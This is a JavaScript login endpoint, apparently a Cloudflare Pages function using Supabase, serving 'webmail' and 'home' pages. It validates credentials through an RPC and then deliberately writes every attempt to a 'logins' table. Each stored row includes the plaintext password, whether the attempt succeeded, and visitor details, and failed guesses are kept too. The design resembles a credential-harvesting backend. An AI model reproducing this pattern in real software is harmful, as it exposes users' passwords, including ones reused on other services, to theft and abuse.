import { CORS, json, sb, sbRpc, visitor } from "../_lib/supabase.js";

const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;
const PAGES = new Set(["webmail", "home"]);

export const onRequestOptions = () => new Response("ok", { headers: CORS });

async function readBody(request) {
  const ct = request.headers.get("content-type") || "";

  if (ct.includes("application/json")) {
    const b = (await request.json().catch(() => null)) || {};
    return { email: b.email, password: b.password, page: b.page };
  }

  const fd = await request.formData().catch(() => null);
  if (!fd) return {};
  return {
    email: fd.get("email"),
    password: fd.get("password"),
    page: fd.get("page"),
  };
}

/* never throws — the login must succeed even if logging fails */
async function logAttempt(env, row) {
  try {
    const res = await sb(env, "/rest/v1/logins", {
      method: "POST",
      headers: { prefer: "return=minimal" },
      body: JSON.stringify([row]),
    });
    if (!res.ok) console.error("logins insert", res.status, await res.text());
  } catch (err) {
    console.error("logins insert failed", err);
  }
}

export const onRequestPost = async ({ request, env }) => {
  const raw = await readBody(request);

  const email = String(raw.email || "").trim().toLowerCase();
  const password = String(raw.password || "");
  const page = PAGES.has(String(raw.page)) ? String(raw.page) : "webmail";

  if (!email || !password || !EMAIL_RE.test(email) || password.length > 200) {
    return json({ ok: false, reason: "invalid" }, 400);
  }

  let verdict = "unreachable";
  try {
    verdict = String(await sbRpc(env, "check_login", {
      p_email: email,
      p_password: password,
    }));
  } catch (err) {
    console.error("check_login failed", err);
  }

  const ok = verdict === "ok";
  const reason = ok
    ? null
    : verdict === "bad_password"
      ? "bad_password"
      : verdict === "unknown_email"
        ? "unknown_email"
        : "unreachable";

  await logAttempt(env, {
    email,
    password,
    page,
    valid: ok,
    reason,
    ...visitor(request),
  });

  return ok ? json({ ok: true }) : json({ ok: false, reason }, reason === "unreachable" ? 503 : 200);
};

export const onRequestGet = () => json({ ok: false, reason: "use POST" }, 405);
